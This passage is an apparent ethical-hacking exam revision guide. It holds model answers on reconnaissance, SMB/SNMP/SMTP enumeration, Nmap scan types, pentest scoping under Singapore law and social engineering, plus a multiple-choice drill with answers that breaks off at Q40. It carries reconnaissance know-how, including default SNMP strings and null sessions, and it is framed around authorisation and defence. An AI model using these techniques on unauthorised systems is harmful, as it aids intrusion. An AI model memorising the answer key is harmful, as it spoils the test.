5. **Distribution** — the attacker tampers with **hardware or software before it reaches the victim**, e.g. a **poisoned update or malicious open-source package**. It gives **any impact, at scale**, because **one supplier compromise reaches every customer who installs it**.
6. **Why the classification matters.** Each class turns into a **decision about what kind of test you run** — and about the **authorisation** you need. Testing a supplier's systems needs **the supplier's permission**, and physical or social tests need **explicit approval of who may be targeted**.
7. **Bonus for the 7th mark.** The real-world trend: third parties were involved in **48% of breaches**, so the distribution class is now as important as the classic remote attack.

---

### SAQ 3 — Cyber Kill Chain vs MITRE ATT&CK vs the CEH lifecycle
**Question:** *Explain how the Cyber Kill Chain, MITRE ATT&CK and the five phases of hacking describe the same attack, and why a defender would use more than one. (7)**

**Model answer**
1. **Kill Chain — seven steps**, describing the **story** of an intrusion in order: **reconnaissance, weaponisation, delivery, exploitation, installation, command & control, actions on objectives**.
2. **CEH lifecycle — five phases**: **reconnaissance, scanning, gaining access, maintaining access, covering tracks**. This is the frame the module itself is organised around, and **fieldwork loops back** on each new foothold.
3. **ATT&CK — the detail.** Columns are **tactics** (the *why*), cells are **techniques** (the *how*), roughly in order, with IDs (e.g. **T1595 Active Scanning**, **T1621 MFA fatigue**) and sub-technique counts.
4. **Mapping them.** A phishing email is **Delivery (step 3)** in the Kill Chain, **Reconnaissance** in the lifecycle, and **Initial Access (T1566)** in ATT&CK. Reconnaissance maps to **Reconnaissance + Resource Development**; gaining access maps to **Delivery + Exploitation** and **Initial Access · Execution · Credential Access · Privilege Escalation**.
5. **Why three views.** The **Kill Chain tells the story** and shows that **breaking any ONE link stops the attack**. The **lifecycle organises a test** into the phases a tester works through. **ATT&CK gives consistent detail** so **reports are comparable and detections are sharable**.
6. **ATT&CK's practical value.** Each technique page carries **mitigations** (e.g. **M1032 MFA**) and **detection analytics**, so a defender moves from "we were hit by MFA fatigue" to a specific control, and a tester reports findings in the same vocabulary.
7. **The caveat.** The three **do not line up exactly** — the edges are approximate and the mapping is the lecturer's own. And **ATT&CK changed**: **v19 (April 2026) split Defense Evasion into Stealth and Defense Impairment**, so material listing **14 tactics** is out of date.

---

### SAQ 4 — Passive and active information gathering
**Question:** *Explain the difference between passive and active information gathering, describe two techniques of each, and explain the legal and defensive implications. (7)**

**Model answer**
1. **The dividing line is CONTACT.** **Passive** gathering reads what is **already public** and **never touches the target's systems**, so the target cannot see it. **Active** gathering **sends packets to the target's own systems** and they answer, so it **can be logged and can trigger alerts**.
2. **Passive technique 1 — WHOIS/RDAP.** A lookup goes to the **registry**, not the target. It returns the **registrar, creation and expiry dates, name servers and DNSSEC status**; **registrant names and addresses are hidden** under ICANN's Registration Data Policy (21 Aug 2025). The **name servers tell you who hosts the DNS**.
3. **Passive technique 2 — certificate transparency and Google dorks.** **crt.sh** lists **subdomain names from public certificate logs** without a packet to the target, though only names **put on certificates** appear. Google dorks (`site:`, `filetype:`, `intitle:`) surface **indexed documents, open directory listings and hidden comments**. Search engines also crawl **what should never have been public**.
4. **Active technique 1 — host discovery.** A **ping sweep** sends one ICMP echo request to **every address** in a range; since **RFC 2644** routers drop directed broadcasts, so it is **not one broadcast**. A reply proves the host is up, but **no reply means unknown, not down** — a firewall that drops ICMP hides a live host. **ARP is better on the LAN** because **no host can ignore ARP and still talk**.
5. **Active technique 2 — DNS enumeration.** **Forward brute force** asks the target's name servers about every name in a wordlist and keeps the ones that resolve; **a zone transfer (AXFR)** asks the primary to copy its **whole zone**, and **if it answers anyone, you receive every record including internal names**.
6. **Legal implications.** Active techniques go **beyond ordinary internet use**, so under **CMA 1993 s2(5)** access is unauthorised without consent for access **"of the kind in question"** — permission must **name the targets and the techniques**, and a normal DNS lookup is not the same as a brute-force sweep. **Each guess can appear in the target's logs.**
7. **Defensive implications.** Passive gathering is **hard to defend against** because the target never sees it — **the defence is to publish less and shrink your footprint**: role mailboxes instead of personal addresses, wildcard certificates, and fewer staff details online. For active gathering, **close unused services, scan yourself before attackers do, and monitor and rate-limit DNS and ICMP**.

---

### SAQ 5 — Enumeration of SMB, SNMP and SMTP
**Question:** *Explain what enumeration is. For SMB, SNMP and SMTP, state the port, the technique and the information each can leak, and explain why that information matters. (7)**

**Model answer**
1. **Definition.** Enumeration is **connecting to a service and querying it to extract valid usernames, machine names, shares, directory names and other information** (EC-Council). It turns *"this port is open"* into *"these are the users and shares behind it"*, and it is **active** — every query can appear in the target's logs.
2. **SMB — TCP 445** (NetBIOS on **137–139**). The technique is a **null session**: a connection to the **`IPC$` share with an empty username and password**, which queries the **SAMR and LSA** services. It leaks **users, groups, shares, the domain name and the password policy**. Separately, **RID cycling** turns account identifiers into names. It matters because **the password policy tells you how many guesses a later attack can make**, and **guest or anonymous shares** may expose files with no password at all.
3. **Why SMB null sessions still exist.** They are **restricted by default since Windows XP and Server 2003** (`RestrictNullSessAccess`), but **Samba's `restrict anonymous` defaults to 0**, **domain controllers sit outside the Windows policy**, and **old NAS devices still run SMBv1**.
4. **SNMP — UDP 161.** The technique is guessing the **default community string**; **`public` for read-only and `private` for read-write**. **v1 and v2c send the string in plain text**, so an adversary can **sniff it off the network**; only **v3 authPriv** both authenticates and encrypts. It leaks the **system description (model, OS, firmware)**, **interfaces and routing table**, **open connections and listening ports**, and on some systems **installed software and user accounts**. It matters because **SET requests change configuration**, so a writable string is effectively **device takeover** — and SNMP runs on UDP, so **a TCP-only scan misses it**.
5. **SMTP — TCP 25.** The technique is **VRFY, EXPN or RCPT TO** against a list of names, because a mail server **must decide for each recipient whether to accept or reject** the message. **`250` means the mailbox exists, `550` means it does not**; `VRFY` is often disabled and answers **`252`**. It leaks **valid usernames and addresses**.
6. **Why the leak matters.** **Valid usernames are half of a login**, so enumeration feeds password attacks such as **spraying**; **valid addresses are phishing targets**; and the SMB **dialect and signing status** tell you whether **SMBv1** or **NTLM relay** is possible.
7. **The finding and the caveat.** **Misconfigured services give away the most, and those are the findings to report** — three of the four services can hand you **usernames**. But **catch-all mail domains accept every address and give false positives**, and an **`open|filtered` result is not proof that a service is there**. The defences are to **disable null sessions and guest access, change default community strings and use SNMPv3, and disable VRFY and reject unknown recipients**.

---

### SAQ 6 — Port states and scan types
**Question:** *Explain the six Nmap port states. Describe how a SYN scan, a FIN scan and an ACK scan each work, and explain why a FIN scan can report every port closed. (7)**

**Model answer**
1. **Six states.** **Open** — an application is actively accepting connections. **Closed** — the port is accessible and answers, but nothing is listening. **Filtered** — packet filtering prevents the probe reaching the port, so the state is **unknown**. **Unfiltered** — accessible, but Nmap cannot tell open from closed. **Open|filtered** — cannot decide, because **silence is what both an open port and a filter produce**. **Closed|filtered** — the replies fit both.
2. **Filtered is not safe.** Filtered means **unknown**. A common mistake is to call a silent port closed — a **closed port answers with a RST**, and **only a missing answer points to a filter**.
3. **SYN scan (`-sS`).** The scanner sends a **SYN** and **never completes the handshake**. A **SYN-ACK** means **open**, a **RST** means **closed**, and **no reply after retransmissions** (or certain ICMP unreachable errors) means **filtered**. It needs **raw-packet privileges** and is Nmap's default when it has them. The **application never sees a completed connection**, so many services log nothing — **but an IDS can still detect it**.
4. **FIN scan (`-sF`).** It sends a **bare FIN** — a request to end a connection that was never opened. It exploits the rule that **a closed port answers any segment that lacks a reset with a RST**, while an **open port drops the odd segment silently**. So: **RST = closed**, **silence = open|filtered**. It has **no SYN bit**, so a **non-stateful filter that only blocks SYN-without-ACK** may pass it.
5. **Why FIN reports everything closed.** **Windows, many Cisco devices and IBM OS/400 send a RST to EVERY probe whatever the port's state.** On such a target **every port looks closed**. That is the **stack's behaviour, not proof that nothing is listening** — which is why the scans are trustworthy only against **RFC-compliant** systems, in practice most **UNIX-based** ones.
6. **ACK scan (`-sA`).** It sends a **bare ACK**, which is **unexpected for a connection that does not exist**. A **stateful firewall drops it** because its **connection table has no matching entry**; a **stateless filter passes it**. A **RST reply means unfiltered** — the packet got through, but the answer says nothing about whether the port is open. **No reply or ICMP unreachable means filtered**. It **never reports a port as open**, so it is run to **learn the ruleset**, then another scan finds what is open behind it.
7. **Choosing.** **No scan type is best** — privileges, the firewall in the path and the question decide. **Connect and SYN are the dependable pair** because they read the handshake directly. **ACK explains the firewall, FIN/XMAS/NULL slip past simple filters, and UDP covers the other protocol.** Testers **combine** them, and **cross-check when two scans disagree**.

---

### SAQ 7 — Designing a penetration test for a scenario
**Question:** *A regional bank in Singapore asks you to test its internet-facing web application before a major release. Describe how you would scope and plan the engagement, and the legal requirements you must satisfy. (7)**

**Model answer**
1. **Pre-engagement and authorisation.** No testing until a **signed contract** grants **written authorisation**, with **scope and rules of engagement** agreed in advance — **MAS TRM expects this even for red-team exercises**. An **NDA** covers what I see, and under the **PDPA** I am a **data intermediary** if I handle personal data, so I must protect it and not keep it longer than needed.
2. **Licensing.** Providing penetration testing **as a business** in Singapore requires a **CSA licence** under the **Cybersecurity Act 2018** — since **11 April 2022**, covering companies and freelancers, and the definition **includes red teaming and social engineering**. Unlicensed work risks **$50,000 and/or 2 years** and cannot be enforced for fees.
3. **Scope.** A **web-application test gives no permission to attack the server's operating system**, and the reverse is equally true. So I would define **user roles, pages and endpoints** in scope, **exclude production DoS**, and name **the targets and the techniques** — CMA s2(5) covers only access **"of the kind in question"**. **Testing outside scope means stop and renegotiate**, not proceed.
4. **Box type and knowledge.** **Grey box** is the sensible default: test accounts **per role**, design documents and network diagrams give **good coverage** while keeping realism reasonable — and **CREST calls grey box the typical pentest**, while **GovTech makes it the minimum** for government systems.
5. **Methodology and team.** A **recognised methodology** so nothing is missed, plus **certified testers** — at minimum **OSCP or CREST CRT**, and I would want the **latest "Mastering CVSS"** certificate for consistent severity scoring. **Scope the effort honestly**: a small network test of **up to 20 IPs is roughly 10–15 man-days**, and a web app is scoped by roles and endpoints rather than addresses.
6. **Lifecycle.** **Pre-engagement → information gathering → fieldwork → reporting → post-engagement.** Fieldwork **loops** on every new foothold, and a **high or critical finding is reported to the client within 24 hours**. Findings are **scored with CVSS**, with business risk for managers and technical detail for engineers.
7. **Legal and ethical limits.** I would **not fix the vulnerabilities, implement countermeasures or accept risks** — the tester **recommends and verifies; the client owns the fix**. Production changes go through **change management**, I use **test data** where possible, I **log every action**, **remove every account and tool I create**, **never delete the client's logs**, **securely destroy data** afterwards under **NIST SP 800-88 Rev. 2** with a **certificate of sanitisation**, and I **stop and escalate** if I find signs a real attacker is already inside.

---

### SAQ 8 — Social engineering: techniques and defences
**Question:** *Describe three social-engineering techniques and explain the controls that best defend against them. Why is a call-back rule more effective than training alone? (7)**

**Model answer**
1. **Definition.** Social engineering is *"the act of deceiving an individual into revealing sensitive information, obtaining unauthorized access, or committing fraud by associating with the individual to gain confidence and trust"* (NIST). It exploits **trust and helpfulness**, and attackers target people because people hold **authority and access**.
2. **Technique 1 — impersonation and pretext.** The attacker poses as a **new employee, a repair person or contractor** (a role that explains why a stranger is in the building), or as an **important user** pushing junior staff into helping. The **pretext** is the **invented story that makes the request sound normal** — ATT&CK calls it **Impersonation (T1656)** — and a convincing one is built from **passive findings**: names, roles and internal terms.
3. **Technique 2 — help-desk calls.** Either **posing as IT** to obtain credentials, or **posing as an employee** to get the password reset and **MFA moved to a device the attacker controls** — sometimes as **layered calls**, the first to learn the reset steps and the later ones to use them. A **SIM swap** can follow. Help desks are good targets **because they are trained to help**.
4. **Technique 3 — phishing and MFA push bombing.** An email posing as a trusted sender leads to a **fake site that captures what the victim types**; **push bombing (T1621)** floods the user with approvals until they tap accept. **URL tricks** — decimal or hex IP hosts, lookalike and homograph domains, shorteners, QR codes — hide the real destination, and **a padlock does not help because certificates are issued to names**.
5. **Control 1 — call-back verification.** For resets and payments, **verify through a separate channel** and **contact the company on a number from the directory**. This defeats impersonation and third-party authorisation **because the attacker cannot prove the identity the directory records**.
6. **Control 2 — process and policy, not just awareness.** **A written policy lets an employee REFUSE a request**, and training makes them use it. **Policy alone is ineffective unless it is taught and reinforced** — a rule the help desk can point to **ends the argument with a caller**.
7. **Control 3 — technical backstops, plus why the call-back rule wins.** **Phishing-resistant MFA (FIDO2/WebAuthn)** is **not susceptible to push bombing or SIM swap** (MFA cut compromise risk **99.22%**, but only phishing-resistant MFA survives these attacks); **DMARC set to reject** blocks spoofed mail; **filtering, macro blocking, ScamShield and 1799** catch the rest. **A call-back rule beats training alone because it does not depend on a judgement call under pressure.** Training asks a junior employee to **challenge someone claiming authority** — precisely the moment people are most reluctant to act — while a call-back rule is **a procedure with no social cost**: the help desk simply **hangs up and dials the directory**. **NCSC's own advice is to stop blaming users and measure how many REPORTED a phish, not how many clicked.** And in a pentest, **report the process weakness, never the person** — results are meant to *"improve security and not to single out individuals"*.

---

## 12. MCQ DRILL — 44 questions (answer letters randomised)

> Same length as two papers. Time yourself: **22 questions in 18 minutes**, twice.
> Answers are collapsed under each question — answer on paper first, then expand.

**Q1.** *(Week 4)* Traceroute works by manipulating which field?

- **A.** The sequence number, so replies can be matched
- **B.** The TCP window size, so the target reports its buffer
- **C.** The IP ID, so each hop is counted
- **D.** The TTL, so each router that decrements it to zero returns ICMP time exceeded

<details><summary>Show answer</summary>

**D — The TTL, so each router that decrements it to zero returns ICMP time exceeded**

Each router lowers the TTL by one and the router that brings it to zero drops the packet and returns ICMP type 11 (time exceeded). Raising the TTL by one per round reveals each hop. The IP ID trick belongs to the idle scan.

</details>

**Q2.** *(Week 6)* What does the masscan README warn about its own speed?

- **A.** It only supports TCP
- **B.** It cannot scan more than 1,000 ports
- **C.** It requires a licence for commercial use
- **D.** Networks often crash under the load it can generate

<details><summary>Show answer</summary>

**D — Networks often crash under the load it can generate**

masscan claims the whole internet in under 5 minutes at 10 million packets per second, with a default of only 100 packets per second, and warns that networks often crash under its load. Raise the rate only with written approval and an agreed test window.

</details>

**Q3.** *(Week 5)* Which SNMPv3 level both authenticates and encrypts?

- **A.** noAuthNoPriv
- **B.** v2c
- **C.** authNoPriv
- **D.** authPriv

<details><summary>Show answer</summary>

**D — authPriv**

authPriv is authenticated and encrypted and is the level to use on most devices. authNoPriv gives integrity without secrecy, and noAuthNoPriv is a username only.

</details>

**Q4.** *(Week 5)* During SMTP user enumeration, a server replies 550 to RCPT TO for a name. What does that mean?

- **A.** The server is refusing all enumeration attempts
- **B.** The mailbox does not exist
- **C.** The server cannot verify, so the user is unknown
- **D.** The mailbox exists

<details><summary>Show answer</summary>

**B — The mailbox does not exist**

Postfix and most servers reject unknown recipients with 550 and accept known ones with 250. 252 means 'cannot verify', which is the usual answer to VRFY when it is disabled. Catch-all domains accept everything and give false positives.

</details>

**Q5.** *(Week 4)* Which DNS record names the servers that handle a domain's email?

- **A.** CNAME
- **B.** MX
- **C.** SOA
- **D.** NS

<details><summary>Show answer</summary>

**B — MX**

MX is the mail exchange record. NS names the authoritative name servers, SOA names the primary server plus the zone's serial and timers, and CNAME is an alias.

</details>

**Q6.** *(Week 2)* A ransomware attack encrypts the file server and the company restores everything from last night's offline backup. Which NIST CSF 2.0 function is that?

- **A.** Respond
- **B.** Identify
- **C.** Protect
- **D.** Recover

<details><summary>Show answer</summary>

**D — Recover**

Recover covers getting back to normal after an incident, and tested backups are the example. Respond covers the incident response plan; Govern sits in the centre, informing the other five.

</details>

**Q7.** *(Week 6)* How many TCP ports does a bare Nmap scan check by default, and what does that catch?

- **A.** All 65,535 - every port
- **B.** Only the well-known ports 0-1023
- **C.** The top 1,000 - roughly 93% of TCP ports and 49% of UDP ports
- **D.** The top 100 - roughly 78% of TCP ports

<details><summary>Show answer</summary>

**C — The top 1,000 - roughly 93% of TCP ports and 49% of UDP ports**

Nmap's default is the top 1,000 ports by frequency of being found open, catching roughly 93% of TCP and 49% of UDP. Top 100 reaches 78% of TCP. The UDP gap is the cost of sampling ports.

</details>

**Q8.** *(Week 4)* Looking up a company's domain registration is which kind of gathering?

- **A.** Active - a DNS query reaches the target's name server
- **B.** Social engineering - it uses a third party
- **C.** Passive - the lookup goes to the registry, never to the target
- **D.** Semi-passive - it needs written authorisation

<details><summary>Show answer</summary>

**C — Passive - the lookup goes to the registry, never to the target**

A registry lookup never touches the target's systems, so the target cannot see it. A single ordinary DNS lookup through a resolver is also passive; PTES calls that semi-passive only when it looks like normal internet use.

</details>

**Q9.** *(Week 6)* Which of these is NOT one of Nmap's six port states?

- **A.** silent
- **B.** unfiltered
- **C.** closed|filtered
- **D.** open|filtered

<details><summary>Show answer</summary>

**A — silent**

The six states are open, closed, filtered, unfiltered, open|filtered and closed|filtered. 'Silent' is not a state; silence is the evidence that leads to open|filtered or filtered, which is why an uncertain state is a result to follow up, not a failure.

</details>

**Q10.** *(Week 1)* Which single row tells a vulnerability assessment, a penetration test and a security audit apart fastest?

- **A.** Whether the test is overt
- **B.** Whether exploitation takes place
- **C.** Whether the tester is certified
- **D.** Whether a report is produced

<details><summary>Show answer</summary>

**B — Whether exploitation takes place**

VA = no exploitation (breadth). PT = real exploitation (depth). Audit = no exploitation and no technical testing at all; it reviews evidence for conformance.

</details>

**Q11.** *(Week 4)* What does an AXFR zone transfer give an attacker?

- **A.** Only the changes since the secondary's last copy
- **B.** The registrar's contact details for the domain
- **C.** Every record in the zone, including internal names, if the primary answers anyone
- **D.** A list of subdomains found in public certificates

<details><summary>Show answer</summary>

**C — Every record in the zone, including internal names, if the primary answers anyone**

AXFR is the full copy from primary to secondary. If the server answers anyone, the attacker receives every record, internal names included, which maps the network without a single exploit. IXFR is the incremental version.

</details>

**Q12.** *(Week 2)* Which Kill Chain step can a defender do nothing about directly, because it happens on the attacker's side?

- **A.** Delivery
- **B.** Weaponisation
- **C.** Command and Control
- **D.** Actions on Objectives

<details><summary>Show answer</summary>

**B — Weaponisation**

Weaponisation couples an exploit with a backdoor on the attacker's own systems, so there is nothing for the defender to block there. Delivery is stopped by email and web filtering; C2 by blocking and monitoring outbound traffic.

</details>

**Q13.** *(Week 1)* Which Computer Misuse Act section covers denial of service?

- **A.** s3 - unauthorised access to computer material
- **B.** s7 - unauthorised obstruction of use of a computer
- **C.** s6 - unauthorised interception of a computer service
- **D.** s8 - unauthorised disclosure of an access code

<details><summary>Show answer</summary>

**B — s7 - unauthorised obstruction of use of a computer**

s7 covers obstruction of use, which is where DoS falls. s3 is basic hacking, s6 is interception such as sniffing, s8 is sharing a password.

</details>

**Q14.** *(Week 5)* Which share does a null session connect to, and with what credentials?

- **A.** C$, with a guest account
- **B.** IPC$, with an empty username and password
- **C.** ADMIN$, with the local administrator account
- **D.** SYSVOL, with a machine account

<details><summary>Show answer</summary>

**B — IPC$, with an empty username and password**

A null session connects to IPC$ (the named-pipe share that cannot be deleted) with empty credentials, then queries the SAMR and LSA services for users, groups, shares, the password policy and the domain name.

</details>

**Q15.** *(Week 2)* How many tactics does the MITRE ATT&CK Enterprise matrix have in version 19, and what changed?

- **A.** 15 - Defense Evasion was split into Stealth and Defense Impairment
- **B.** 14 - Defense Evasion was merged into Privilege Escalation
- **C.** 12 - Execution was removed as a tactic
- **D.** 15 - Collection and Exfiltration were merged

<details><summary>Show answer</summary>

**A — 15 - Defense Evasion was split into Stealth and Defense Impairment**

Version 19 (April 2026) split Defense Evasion into Stealth and Defense Impairment, giving 15 tactics. Material listing 14 tactics is pre-v19.

</details>

**Q16.** *(Week 1)* Penetration testing as a business in Singapore has required a CSA licence since:

- **A.** 31 December 2026
- **B.** 1 January 2018
- **C.** 9 February 2026
- **D.** 11 April 2022

<details><summary>Show answer</summary>

**D — 11 April 2022**

The Cybersecurity Act 2018 came into force for licensing on 11 April 2022. Unlicensed provision risks $50,000 and/or 2 years, and the provider cannot sue to recover fees. 31 December 2026 is the deadline for the Cyber Trust mark or ISO 27001.

</details>

**Q17.** *(Week 6)* A client asks you to scan 4,000 hosts over one weekend. Their shop is at one name that returns six addresses. What should you do first?

- **A.** Scan the name and accept whatever answers
- **B.** Scan one host and assume the rest are identical
- **C.** Resolve the name and scan the six addresses that are in scope
- **D.** Scan only the largest address range owned by their ISP

<details><summary>Show answer</summary>

**C — Resolve the name and scan the six addresses that are in scope**

Probes sent to a name can land on different machines and the results blend, and Nmap scans only the first address unless told otherwise. Resolve once, list every address, and scan only what is in scope - a provider's range is not the client's to authorise.

</details>

**Q18.** *(Week 5)* Which SNMP community string is the vendor default for READ-ONLY access?

- **A.** private
- **B.** readonly
- **C.** admin
- **D.** public

<details><summary>Show answer</summary>

**D — public**

Vendor defaults are public for read-only and private for read-write. On v1 and v2c the string travels in plain text and can be sniffed; CISA advisory AA25-239A notes many compromised devices used public and private.

</details>

**Q19.** *(Week 2)* How quickly does the Essential Eight expect critical vulnerabilities in internet-facing services to be patched?

- **A.** Within 48 hours
- **B.** Within 24 hours
- **C.** Within 7 days
- **D.** Within 30 days

<details><summary>Show answer</summary>

**A — Within 48 hours**

The ASD Essential Eight sets 48 hours for critical vulnerabilities in internet-facing services, and requires phishing-resistant MFA at maturity level 2. The 24-hour figure belongs to reporting a critical pentest finding.

</details>

**Q20.** *(Week 6)* Which range holds the system (well-known) ports?

- **A.** 1-999
- **B.** 0-1023
- **C.** 49152-65535
- **D.** 1024-49151

<details><summary>Show answer</summary>

**B — 0-1023**

0-1023 are system ports assigned through IETF Review or IESG Approval; 1024-49151 are user ports; 49152-65535 are dynamic and any program may pick one. It is a convention, not a guarantee.

</details>

**Q21.** *(Week 4)* A host blocks ICMP, but ARP discovery still finds it. Why?

- **A.** ARP probes are sent as broadcast ICMP
- **B.** ARP replies are generated by the router on the host's behalf
- **C.** A host cannot ignore ARP and still communicate on the LAN
- **D.** ARP uses TCP port 445, which is always open

<details><summary>Show answer</summary>

**C — A host cannot ignore ARP and still communicate on the LAN**

ARP maps IP to MAC and has no authentication, so a host must answer to talk on the segment. ARP broadcasts stay inside one segment, so it does not work against servers across a router.

</details>

**Q22.** *(Week 1)* Risk is best defined as which combination?

- **A.** Control x Compliance
- **B.** Impact / Likelihood
- **C.** Threat x Vulnerability
- **D.** Likelihood x Impact

<details><summary>Show answer</summary>

**D — Likelihood x Impact**

NIST: risk is a function of the impact if something bad happens and the likelihood that it will. Priority goes to the highest product, usually scored with CVSS. An easy flaw on a low-value server can be a smaller risk than a hard flaw in the payroll database.

</details>

**Q23.** *(Week 6)* A UDP scan of a port returns ICMP type 3, code 3. What state is reported?

- **A.** Closed
- **B.** Filtered
- **C.** Open or filtered
- **D.** Open

<details><summary>Show answer</summary>

**A — Closed**

ICMP port unreachable (type 3, code 3) is the only proof a UDP port is closed, and the only state the host itself announces. Other ICMP unreachable codes mean filtered; silence means open|filtered.

</details>

**Q24.** *(Week 1)* What does a Vulnerability Disclosure Programme actually give a researcher?

- **A.** No permission to test - only a route to report a weakness already come across
- **B.** A cash reward scaled by the severity of the finding
- **C.** Immunity from civil liability if no data is downloaded
- **D.** Written permission to test any system listed in scope

<details><summary>Show answer</summary>

**A — No permission to test - only a route to report a weakness already come across**

A VDP is report-only. GovTech's VDP states it gives no exemption or immunity from civil or criminal liability. Permission plus payment is a bug bounty, and only for listed systems and allowed techniques.

</details>

**Q25.** *(Week 2)* T1621, Multi-Factor Authentication Request Generation, sits in which tactic?

- **A.** Initial Access
- **B.** Impact
- **C.** Credential Access
- **D.** Persistence

<details><summary>Show answer</summary>

**C — Credential Access**

T1621 sits in Credential Access (TA0006) because the attacker already has the password and keeps triggering MFA prompts until the user approves. Mitigations are M1036 Account Use Policies and M1032 MFA.

</details>

**Q26.** *(Week 6)* What can an ACK scan report?

- **A.** Open, closed or filtered
- **B.** Open or open|filtered
- **C.** Unfiltered or filtered - it never reports a port as open
- **D.** Only open ports

<details><summary>Show answer</summary>

**C — Unfiltered or filtered - it never reports a port as open**

An ACK for a connection that does not exist is unexpected: a stateful firewall drops it and a stateless filter passes it, so a RST means unfiltered and silence means filtered. It cannot tell open from closed, so run another scan afterwards.

</details>

**Q27.** *(Week 4)* What is the main limitation of certificate transparency as a discovery technique?

- **A.** It cannot be searched without an API key
- **B.** It only works for .com domains
- **C.** It requires sending packets to the target
- **D.** It only reveals names that were put on certificates

<details><summary>Show answer</summary>

**D — It only reveals names that were put on certificates**

CT logs list subdomain names from publicly trusted certificates without contacting the target, but internal hosts and names covered by a wildcard do not appear. crt.sh held 172 certificates for zonetransfer.me yet named only 2 hosts, while the zone had more than 40.

</details>

**Q28.** *(Week 6)* In an idle scan, the zombie's IP ID rises by two between the two probes. What does that mean?

- **A.** The port is open
- **B.** The zombie is not idle
- **C.** The port is closed or filtered
- **D.** The scan failed

<details><summary>Show answer</summary>

**A — The port is open**

Plus one means the zombie sent nothing but its answer to the second probe, so the port was closed or filtered. Plus two means the zombie also sent a RST to the target's SYN-ACK, so the port is open. A larger jump means the zombie is not idle.

</details>

**Q29.** *(Week 1)* Which of these is NOT a pentester's responsibility?

- **A.** Patching the vulnerabilities they find
- **B.** Proving a flaw with a minimum-data proof of concept
- **C.** Removing every account and tool they created
- **D.** Reporting a critical finding within 24 hours

<details><summary>Show answer</summary>

**A — Patching the vulnerabilities they find**

The tester recommends and verifies; the client owns the fix. Production changes go through the client's change management, and risk acceptance is the client's decision.

</details>

**Q30.** *(Week 2)* CrowdStrike found that 82% of its detections involved no malware. What is the defensive lesson?

- **A.** Antivirus signatures alone are not enough - use allowlisting, EDR and segmentation
- **B.** Endpoint detection is unnecessary
- **C.** Malware is no longer a threat
- **D.** Only network detection matters

<details><summary>Show answer</summary>

**A — Antivirus signatures alone are not enough - use allowlisting, EDR and segmentation**

82% of detections involved no malware, so signature-based antivirus cannot carry the load. Application allowlisting, EDR, least privilege and segmentation are needed. The CISA web-shell case adds that endpoint tools alone are not enough without network-level protection.

</details>

**Q31.** *(Week 6)* Which tool turns a discovered service version into known exploit code?

- **A.** searchsploit, which searches Exploit-DB
- **B.** masscan, which scans ports quickly
- **C.** enum4linux-ng, which enumerates SMB
- **D.** nikto, which scans web servers

<details><summary>Show answer</summary>

**A — searchsploit, which searches Exploit-DB**

searchsploit maps versions and scan output to Exploit-DB entries. nikto is a web server scanner, enum4linux-ng enumerates SMB, and masscan is a fast port scanner. The chain is: fingerprint, then CVE/NVD for severity, then Exploit-DB for code.

</details>

**Q32.** *(Week 2)* Sniffing unencrypted network traffic is which class of attack?

- **A.** Insider - it needs legitimate access
- **B.** Close-in - it needs physical proximity
- **C.** Active - it modifies the packet stream
- **D.** Passive - it threatens confidentiality and is hard to spot

<details><summary>Show answer</summary>

**D — Passive - it threatens confidentiality and is hard to spot**

Nothing is changed and nothing unusual appears in the logs, so a passive attack is hard to detect and threatens confidentiality. Encryption is the defence.

</details>

**Q33.** *(Week 4)* Which control answers the weakness that TSIG alone cannot fix, because it adds no confidentiality?

- **A.** Removing the SOA record
- **B.** Split-horizon DNS
- **C.** Zone transfer over TLS (XoT)
- **D.** Hidden primary

<details><summary>Show answer</summary>

**C — Zone transfer over TLS (XoT)**

TSIG authenticates the transfer request but does not encrypt it, so XoT (RFC 9103) adds encryption. Hidden primary removes the obvious target, and split-horizon DNS keeps internal names off public servers.

</details>

**Q34.** *(Week 2)* A compromised software update reaches every one of a vendor's customers. Which attack class is this?

- **A.** Insider - because the vendor was trusted
- **B.** Distribution - a supply-chain attack
- **C.** Close-in - because the update is delivered physically
- **D.** Active - because the payload executes

<details><summary>Show answer</summary>

**B — Distribution - a supply-chain attack**

Distribution attacks tamper with hardware or software before it reaches the victim, so one supplier compromise reaches many victims who install the malware themselves as a normal update. OWASP Top 10:2025 lists Software Supply Chain Failures as A03.

</details>

**Q35.** *(Week 5)* What is CIFS?

- **A.** A dialect of SMB, not a separate Linux protocol
- **B.** The successor to SMB 3.1.1
- **C.** A Windows naming service on UDP 137
- **D.** A separate Linux file-sharing protocol

<details><summary>Show answer</summary>

**A — A dialect of SMB, not a separate Linux protocol**

CIFS (Common Internet File System) is a dialect of SMB. Samba provides SMB on Linux and NAS boxes, but CIFS is not a separate protocol.

</details>

**Q36.** *(Week 6)* Every port on a target returns 'closed' to a FIN scan, but a SYN scan of the same host shows 135 and 445 open. What is happening?

- **A.** The host has no listening services
- **B.** A firewall is blocking the SYN scan
- **C.** The target is probably Windows, which resets every odd-flag probe
- **D.** The FIN scan is more accurate than the SYN scan

<details><summary>Show answer</summary>

**C — The target is probably Windows, which resets every odd-flag probe**

Windows, many Cisco devices and IBM OS/400 send a RST to every probe whatever the port's state, so all ports look closed. The scans are trustworthy only against RFC-compliant stacks, in practice most UNIX-based ones. Trust the SYN scan.

</details>

**Q37.** *(Week 1)* True or false: a black-box test is what black-hat hackers do.

- **A.** False - but only because black hats use white-box methods
- **B.** True - black box is the unauthorised version
- **C.** False - hats describe the person, boxes describe the test
- **D.** True - both attack without prior knowledge

<details><summary>Show answer</summary>

**C — False - hats describe the person, boxes describe the test**

Hats answer 'authorised? intent?'. Boxes answer 'how much does the tester know?'. Every box test is done with permission; only the hats include people without it.

</details>

**Q38.** *(Week 4)* How many usable host addresses does a /24 contain?

- **A.** 256
- **B.** 254
- **C.** 512
- **D.** 255

<details><summary>Show answer</summary>

**B — 254**

A /24 has 256 addresses, less the network and broadcast addresses, leaving 254 usable. The lecture uses this to describe a ping sweep's range.

</details>

**Q39.** *(Week 1)* A client gives the tester only IP ranges and public URLs, with no accounts, diagrams or source code. This is:

- **A.** White box - most comprehensive, most client effort
- **B.** Grey box - GovTech's minimum for government systems
- **C.** An internal test, because no credentials were supplied
- **D.** Black box - most realistic, least coverage

<details><summary>Show answer</summary>

**D — Black box - most realistic, least coverage**

Black box = target only. Realism and coverage run in opposite directions: black box is the most realistic but the least comprehensive, and much of the tester's limited time goes on reconnaissance.

</details>

**Q40.** *(Week 4)* Which of these is an ACTIVE technique?

- **A.** Reading a company's job ads on a recruitment site
- **B.** Reading an archived page on the Wayback Machine
- **C.** Attempting a DNS zone transfer
- **D.** Searching certificate transparency logs on crt.sh

<details><summary>Show answer</summary>

**C — Attempting a DNS zone transfer**

